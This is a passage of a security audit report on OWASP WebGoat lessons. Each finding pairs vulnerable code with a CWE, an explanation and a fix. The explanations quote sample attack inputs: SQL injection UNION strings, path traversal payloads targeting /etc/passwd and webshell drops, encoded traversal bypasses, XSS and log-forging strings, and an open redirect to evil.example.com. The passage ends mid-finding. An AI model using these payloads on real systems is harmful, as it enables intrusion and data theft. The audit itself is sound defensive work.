- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC key used to sign and verify all JWTs is a hard-coded constant (the Base64 encoding of the string `"victory"`) compiled into the source and visible to anyone with access to the artifact or source. An attacker can simply compute `base64("victory")` and forge arbitrary tokens. This is directly exploitable against the admin authorization check in `resetVotes` (line 202): an attacker crafts a token with `"admin": "true"` signed with the known key, calls `POST /JWT/votings`, and resets all votes — bypassing the only authorization control on that endpoint. The same forged token grants full user-level access in `getVotes` and `vote`.

### [MEDIUM] Broken authentication via substring match on username
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-288 (Authentication Bypass Using Alternate Path) / CWE-184 (Incomplete List of Disallowed Inputs)
- **Evidence**:
```java
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
- **Explanation**: The user whitelist is a plain `String`, so `contains()` performs a substring check rather than an exact-name comparison. Any attacker-supplied value that is a substring of `"TomJerrySylvester"` is accepted as a valid login — e.g. `user=om`, `user=erry`, `user=Sylv`, or even `user=TomJerr`. The attacker receives a validly signed JWT cookie (line 115-121) for a nonexistent user, and since `getVotes` (line 144) and `vote` (line 180) use the same flawed `validUsers.contains(user)` check, the forged login grants full user privileges (access to `UserView` data and the ability to cast votes) without ever knowing a real account name.

### [LOW] Session cookie missing HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie carrying the bearer JWT is set without `HttpOnly` or `Secure` attributes (same at lines 125-126). Any XSS in the application can read the token via `document.cookie`, and the token will also be transmitted over plaintext HTTP, enabling interception.

### [LOW] JWT issued without expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112-119`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The token sets only an `iat` (notably set 10 days in the future) and no `exp` claim, so it never expires and cannot be invalidated. A stolen or forged token remains valid indefinitely, allowing persistent access to the voting endpoints.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` (key ID) value is taken directly from the attacker-controlled JWT header and concatenated into a SQL query without any parameterization. An attacker crafts a JWT whose header contains a `kid` such as `x' UNION SELECT 'base64EncodedSecret' FROM jwt_keys WHERE id='` (or simply a quote to probe with error messages, since the raw `SQLException` message is returned to the user at line 88, enabling error-based SQL injection). By controlling the query result, the attacker controls the signing key returned to the JWT parser, allowing them to sign a forged token with `username: Tom` and pass verification at line 95, or to make the parser throw/return `null` to bypass signature verification paths. Impact: authentication bypass (forged JWT accepted as Tom) and potential database data exposure via error-based/UNION injection. The fix is to use a `PreparedStatement` with a bound parameter for `kid`, and to treat the `kid` header as untrusted input.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive password logged in plaintext (Log Injection of credentials into logs)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
}
```
- **Explanation**: The constructor generates the Admin password and immediately writes it to the application log via `log.info`, merely Base64-encoded (which is encoding, not encryption — it is trivially reversible with `Base64.getDecoder()`). Any attacker or low-privileged operator who can read application log files, log aggregation dashboards (e.g., Kibana/Splunk), stdout in container environments, or shared logging infrastructure can decode the Base64 value and obtain the Admin credential. This is a real credential exposure: the password grants access to the `/LogSpoofing/log-bleeding` endpoint as user `Admin` (line 43). The password should never be logged; if logging is required for the exercise, it must be redacted, and the credential should be stored securely rather than leaked to logs.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Log Injection / Log Spoofing via unsanitized user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-33`
- **CWE**: CWE-117
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
- **Explanation**: The user-controlled `username` is embedded into log/output content, and only the newline character (`\n`) is neutralized. An attacker can supply a carriage return (`\r`) — which is not replaced — to forge additional log lines (e.g., `john\r\nINFO: admin logged in successfully`), spoofing log entries to mislead auditors, hide malicious activity, or corrupt log-based alerting. The check on lines 28–30 only blocks `<p>`/`<div>` and does nothing to prevent control-character injection into log streams. The proper fix is to sanitize/encode all line-breaking control characters (`\r`, `\n`, and related sequences) before the value reaches any log sink, or use a logging framework with output escaping.

### [LOW] Reflected XSS via insufficient output filtering
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
...
return success(this).output(username).build();
```
- **Explanation**: The attacker-controlled `username` is converted with `<br/>` (indicating the value is rendered as HTML in the client) and echoed back in the response `output`. The only filtering is a blocklist for the literal strings `<p>` and `<div>`; any other HTML/JavaScript payload (e.g., `<img src=x onerror=alert(1)>`, `<script>`, or event-handler attributes) passes through. If the response output is rendered as HTML by the client, an attacker can execute arbitrary script in the context of the user viewing the result (reflected XSS). Contextual output encoding (e.g., `HtmlUtils.htmlEscape`) should be applied instead of a blocklist.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password hash computed with fast, statically salted SHA-256 and exposed in user display object
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (CWE-759 also applies)
- **Evidence**:
```java
protected String genUserHash(String username, String password, String passwordSalt)
    throws Exception {
  MessageDigest md = MessageDigest.getInstance("SHA-256");
  // salting is good, but static & too predictable ... short too for a salt
  String salted = password + passwordSalt + username;
  // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
  byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
  return Base64.getEncoder().encodeToString(hash);
}
```
- **Explanation**: The user's plaintext password is hashed with a single round of SHA-256, a fast general-purpose hash unsuitable for password storage, using a salt that is static, short, and predictable (and further weakened because the username is appended, making the input structure trivially guessable). An attacker who obtains this hash (e.g., from a database dump or from the `userHash` field exposed via the Lombok-generated `getUserHash()` on the `DisplayUser` object handed to admin views) can brute-force or precompute the plaintext password at billions of guesses per second on commodity GPUs, since the static salt can be factored out into a reusable rainbow table. The impact is credential compromise of user accounts. Passwords should be hashed with a memory-hard, salted KDF such as bcrypt, scrypt, or Argon2 with a per-user random salt.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded predictable password salts (constant salt)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-760 (Use of a One-Way Hash with a Predictable Salt) / CWE-759
- **Evidence**:
```java
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: These static, compile-time constants are used as password salts for the users created in this lesson. Because the salt values are fixed, predictable, and shared across users (one for "simple" users, one for the admin), they do not provide the protection salts are meant to give: identical passwords produce identical hashes, and precomputed dictionary/rainbow-table attacks against these known salts become trivial. An attacker who obtains the password hashes (e.g., from a database dump) can crack them far more easily than with per-user random salts. Note: the naming (`DeliberatelyInsecure`) indicates this is an intentional fixture for the WebGoat training lesson, so the practical impact is confined to the training environment, hence LOW severity.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user creation endpoint allows privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The `addUser` endpoint is mapped to both `/access-control/users` and `/access-control/users-admin-fix` but performs no authentication/authorization check whatsoever — unlike `usersFixed`, which at least verifies `currentUser.isAdmin()`. Any unauthenticated or low-privileged user can send a crafted JSON `User` object (e.g., with the admin flag set, depending on the `User` model's `isAdmin` field) directly to `POST /access-control/users`. The server persists the attacker-controlled entity verbatim, allowing creation of an admin account and full privilege escalation. This is a classic missing function-level access control flaw (the endpoint was intended to be admin-only, as evidenced by the `users-admin-fix` path).

### [MEDIUM] Unauthenticated endpoint exposes all user records including password material
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50-59`
- **CWE**: CWE-200
- **Evidence**:
```java
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: The JSON endpoint `/access-control/users` returns all users in the system with no authorization check (contrast with `usersFixed`, which enforces admin role). An attacker can enumerate every user account and, since `DisplayUser` is constructed with `PASSWORD_SALT_SIMPLE`, the response includes password-related material hashed with a weak/simple salt, enabling offline password cracking and targeted attacks against the enumerated accounts.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via Unvalidated User-Supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation against an allowlist of trusted hosts. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` (or `//evil.example.com`, or an encoded variant) that returns a 302 redirect from the trusted application to an attacker-controlled site. Because the redirect originates from the legitimate application's domain, victims (e.g., users following a phishing link, or browsers/HTTP clients trusting the origin) are more likely to be deceived, enabling phishing, malware delivery, or OAuth/token-leak attacks that rely on redirecting to attacker-controlled endpoints.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Unvalidated user-supplied filename leads to path traversal in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-43`
- **CWE**: CWE-22 (also CWE-434)
- **Evidence**:
```java
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The `fullName` request parameter is fully attacker-controlled and is passed without any validation, sanitization, or canonicalization into `execute()` (implemented in `ProfileUploadBase`), where it is used to construct the destination path for the uploaded file on the server filesystem. An attacker can supply values such as `../../../../../etc/passwd`-style relative paths (e.g., `fullName=../../../webgoat/evil.jsp` or targeting startup directories) to write uploaded content outside the intended profile directory — arbitrary file write, which on a servlet container can lead to remote code execution (e.g., overwriting configuration files or dropping files into executable locations). The endpoint is unauthenticated beyond session presence (`consumes = ALL_VALUE`) and performs no whitelist check on the filename, no normalization of `..` sequences, and no verification that the resolved path remains within the intended base directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in file upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is attacker-controlled and is passed unsanitized as a path component to `new File(uploadDirectory, fullName)`. A value such as `../../../../../etc/passwd` or `..\\..\\webapps\\app\\shell.jsp` resolves the target file outside the intended per-user upload directory, letting the attacker create and overwrite arbitrary files with the uploaded content at the privileges of the application (e.g., writing a JSP webshell, overwriting configuration, corrupting files). The code only *detects* the traversal after the fact (`attemptWasMade` at line 55, comparing canonical parent paths) — by that point the file has already been written, so the check has no preventive effect.

### [MEDIUM] Path Traversal in user directory construction allows arbitrary directory deletion/creation
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70-74`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is concatenated into the path without validation. If the caller passes a user-supplied value (the lesson exposes this as a request parameter/path variable in the attack endpoint), a username like `../../users/attacker-target` escapes the `PathTraversal` base directory. Since any pre-existing directory at the resolved location is **recursively deleted** (`FileSystemUtils.deleteRecursively`) before being recreated, an attacker can destroy arbitrary directories in the filesystem (denial of service / data destruction) and force directory creation at arbitrary locations. The same unsanitized concatenation pattern is repeated at line 103 in `getProfilePictureAsBase64`. `username` should be validated (e.g., allow-list `[a-zA-Z0-9_-]+`) before being used in a filesystem path.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete input sanitization allows path traversal via filter bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22 (also CWE-184 – incomplete list of disallowed inputs)
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only protection against path traversal in the uploaded filename is a single, naive `String.replace("../", "")`. This blacklist-style sanitization is trivially bypassable:
  - Nested sequences such as `....//` or `..././` collapse back into `../` after the replacement is applied (`....//` → `../`).
  - Encoded or alternative separators are not handled: `..\..` on Windows, or a single `..` combined with `/` inserted after the filter pass.
  - Absolute paths (e.g. `/etc/passwd` style targets) and `..` sequences without the exact `../` literal are not filtered at all.

  An attacker submits a multipart request to `/PathTraversal/profile-upload-fix` with `fullNameFix=....//....//....//tmp/evil.jsp` (or an absolute path). The filter strips one `../` layer, and the resulting filename still traverses outside the intended upload directory when passed to `execute()` in `ProfileUploadBase`. The impact is arbitrary file write/read relative to the server process (e.g., overwriting configuration, writing webshells, or reading files via the companion `getProfilePicture` endpoint), depending on how the base class resolves and stores the file. The correct fix is to normalize the path and verify it resolves within the intended directory (canonicalization + `startsWith` check on the canonical base path), or to strip all path components and use a server-generated filename.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal / Arbitrary File Read via URL-encoded blacklist bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-106`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");

  if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
    return ResponseEntity.ok()
        .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
        .body(FileCopyUtils.copyToByteArray(catPicture));
  }
```
- **Explanation**: The `id` request parameter is concatenated directly into a `File` path that is later read and returned to the client (`FileCopyUtils.copyToByteArray`). The only defense is a blacklist on the *raw* query string (`getQueryString()`), which can be trivially bypassed with URL encoding: `request.getParameter("id")` decodes the value, so a request like `/PathTraversal/random-picture?id=%2e%2e%2fpath-traversal-secret.jpg` passes the `..` and `/` check while resolving to `../path-traversal-secret.jpg` relative to the cats directory. An attacker can traverse to any readable file on the server (e.g. `id=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`, keeping in mind the appended `.jpg` and the `exists()` branch which returns the file contents base64-encoded, and the secret branch which returns raw bytes). Impact: arbitrary file read on the host, potentially exposing configuration files, credentials, and private keys. The correct fix is to normalize/canonicalize the resolved path and verify it is still contained within `catPicturesDirectory` (e.g. `Path.toRealPath().startsWith(basePath)`), not to blacklist characters.

### [MEDIUM] Directory listing disclosure on missing file
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-548 (Exposure of Information Through Directory Listing)
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the handler calls `listFiles()` on the *resolved parent directory* of the attacker-controlled path and returns the full listing in the response body. Combined with the traversal bypass above (or even without it, since traversal characters are only checked in the raw query string), an attacker can enumerate the contents of any directory on the server (e.g. `id=%2e%2e%2f%2e%2e%2f` yields a listing of the parent of the cats directory), revealing file names that can then be targeted for retrieval. Impact: information disclosure that facilitates further exploitation of the file-read vulnerability.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – arbitrary file write via unvalidated ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22 (Path Traversal) / CWE-409 (Improper Handling of Highly Compressed Data / Zip Bomb context — entry name traversal)
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name (`e.getName()`) is used directly to construct the destination path without any validation or canonicalization. An attacker uploads a crafted ZIP archive containing entries with names such as `../../../../../../etc/cron.d/pwn` or `../../../webapps/app/shell.jsp`. `new File(tmpZipDirectory, e.getName())` resolves the `..` sequences, so `Files.copy(...)` writes attacker-controlled content to arbitrary locations on the filesystem outside the intended temporary directory. This arbitrary file write can lead to remote code execution (e.g., overwriting configuration files, startup scripts, or dropping files into web-servable/executable directories) or corrupting critical system files. The endpoint is reachable by any authenticated user via `POST /PathTraversal/zip-slip` with a file named `*.zip`; the extension check on line 58 applies only to the multipart filename, not to the entry names inside the archive.

### [LOW] Path traversal in uploaded file name used for temp file location
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: The client-supplied original filename is resolved against the temp directory without sanitization. A filename containing `../` sequences (while still ending in `.zip`, e.g. `../../evil.zip`) causes the uploaded archive to be written outside the temporary directory. Impact is limited compared to the Zip Slip issue (the content is a ZIP file and the attacker only controls the write location, not arbitrary paths with arbitrary extension control beyond `.zip`), but it still allows writing files into unintended directories.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Cookie-based authentication without integrity protection (forgeable auth cookie)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-97`
- **CWE**: CWE-347
- **Evidence**:
```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: The `spoof_auth` cookie is the sole authentication credential, and its value is merely an *encoded* (reversibly transformed) username with no MAC, signature, or server-side session backing it. Any client who observes a cookie for one user (e.g., their own `webgoat` cookie, which is even echoed back in the response at line 80) can reverse the encoding to learn the format, re-encode the value `tom`, and replay it. `cookieLoginFlow` then authenticates the attacker as `tom` with no verification that the cookie was issued by the server. This is a complete authentication bypass / privilege escalation via cookie forgery. The cookie must carry an HMAC over the username with a server-side secret (or better, an opaque server-side session ID), and the login state should be validated server-side.

### [LOW] Authentication cookie created without HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74-77`
- **CWE**: CWE-1004
- **Evidence**:
```java
    String newCookieValue = EncDec.encode(lowerCasedUsername);
    Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
    newCookie.setPath("/WebGoat");
    newCookie.setSecure(true);
    response.addCookie(newCookie);
```
- **Explanation**: The `spoof_auth` cookie is set with `Secure` but without `HttpOnly`. Any XSS in the application can read the cookie via `document.cookie`, allowing an attacker to steal the authentication credential and impersonate the victim (which, combined with the forgeable cookie above, is trivially replayable). Set `newCookie.setHttpOnly(true);`.

### [LOW] Hardcoded plaintext credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Valid username/password pairs, including for the `admin` account, are hardcoded in plaintext in the source. Anyone with access to the source or the compiled artifact (or the class file constants) obtains valid credentials for all accounts. Credentials should be stored externally in a secrets manager or at minimum as salted hashes, not in code.

### [LOW] Reflected exception message in error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:91-93`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
```
- **Explanation**: The raw exception message from decoding an attacker-supplied cookie is reflected back in the response output. Exception messages may include internal implementation details (class names, stack fragments, or the raw attacker input echoed by the decoder), aiding attackers in fingerprinting the framework and crafting further attacks. Return a generic error message instead.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Reversible, unkeyed encoding used to protect cookie values (forgeable tokens)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-29`
- **CWE**: CWE-327
- **Evidence**:
```
private static final String SALT = RandomStringUtils.randomAlphabetic(10);
...
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "protection" applied to cookie values is a chain of reversible transformations (lowercase → append fixed suffix → string reversal → hex → Base64). The `SALT` is not a secret key and provides no integrity: it is a static value embedded in every produced token. An attacker who obtains a single valid cookie (e.g., their own session cookie or one captured via XSS/network sniffing) can trivially reverse the scheme — Base64-decode, hex-decode, reverse the string — and read the last 10 characters to recover the `SALT`. They can then craft an arbitrary value (e.g., another user's identifier or an admin role value), append the recovered salt, and produce a perfectly valid forged cookie. Since there is no keyed MAC, signature, or server-side secret involved, any client can mint arbitrary cookie values, leading to authentication/authorization bypass (cookie tampering / broken access control). The fix is to use a server-side secret with an HMAC (e.g., `HmacSHA256`) over the value, or encrypt-and-authenticate the cookie with a proper construction, rather than obfuscation with a recoverable suffix.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string concatenation of user-controlled request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
public AttackResult injectableQuery(String accountName) {
    String query = "";
    try (Connection connection = dataSource.getConnection()) {
      boolean usedUnion = this.unionQueryChecker(accountName);
      query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

      return executeSqlInjection(connection, query, usedUnion);
```
```java
    ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL query (line 54) and executed with `Statement.executeQuery` (line 72) instead of a `PreparedStatement` with bound parameters. An attacker can supply input such as `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --` to break out of the string literal, alter the query semantics (UNION-based extraction), and read arbitrary data from the database (e.g., the `user_system_data` table containing passwords). Depending on the underlying database, stacked or boolean-based injection could also be used for further enumeration or modification. The `unionQueryChecker` regex is only used to select a success message and imposes no sanitization. Impact: full read access to the application database from an unauthenticated/low-privileged HTTP endpoint. (Note: this is intentional for the WebGoat lesson, but the code as written is a genuinely exploitable SQL injection endpoint.)

### [LOW] Reflected SQL error messages and query disclosure in responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:58-59`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception e) {
      return failed(this)
          .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
          .build();
    }
```
- **Explanation**: Exception messages (including the raw SQL exception text) and the fully constructed query are returned verbatim in the HTTP response (also at lines 77, 90, 105, and 112). This gives attackers direct feedback for crafting injection payloads and discloses internal implementation details (class names, SQL schema hints), easing further exploitation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-controlled request parameter `action_string` (bound to `POST /SqlInjection/attack10`) is concatenated directly into the SQL statement and executed with a plain `java.sql.Statement` instead of a prepared statement with parameter binding. An attacker can break out of the `LIKE '%...%'` context and inject arbitrary SQL — e.g. `action_string` = `%' OR '1'='1` to dump all rows of `access_log`, or use statement-appending/stacking techniques (depending on the underlying HSQLDB/Derby configuration) to modify or drop data. The lesson even rewards `DROP TABLE access_log`, confirming arbitrary statement execution is possible. Impact: full read/modification/destruction of the lesson database and potential information disclosure. The fix is to use a `PreparedStatement` with a bound parameter (note the `LIKE` wildcard would still need to be handled safely).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unsanitized concatenation into PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter (`accountName`) is concatenated directly into the SQL query string, while only `login_count` is bound as a parameter. Using a `PreparedStatement` here provides no protection because the vulnerable input is part of the SQL text itself, not a bound parameter. An attacker can supply a `userid` such as `1 OR 1=1` (or `x' UNION SELECT ... --`) to bypass the `userid` restriction, dump arbitrary rows from `user_data`, or use UNION-based/stacked techniques (depending on the DB) to extract data from other tables. The application also reflects the constructed query and raw `SQLException` messages back to the user (lines 82, 97, 104), which aids exploitation by revealing query structure and database errors. The fix is to bind `accountName` as a second parameter (`userid= ?`) instead of concatenating it.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
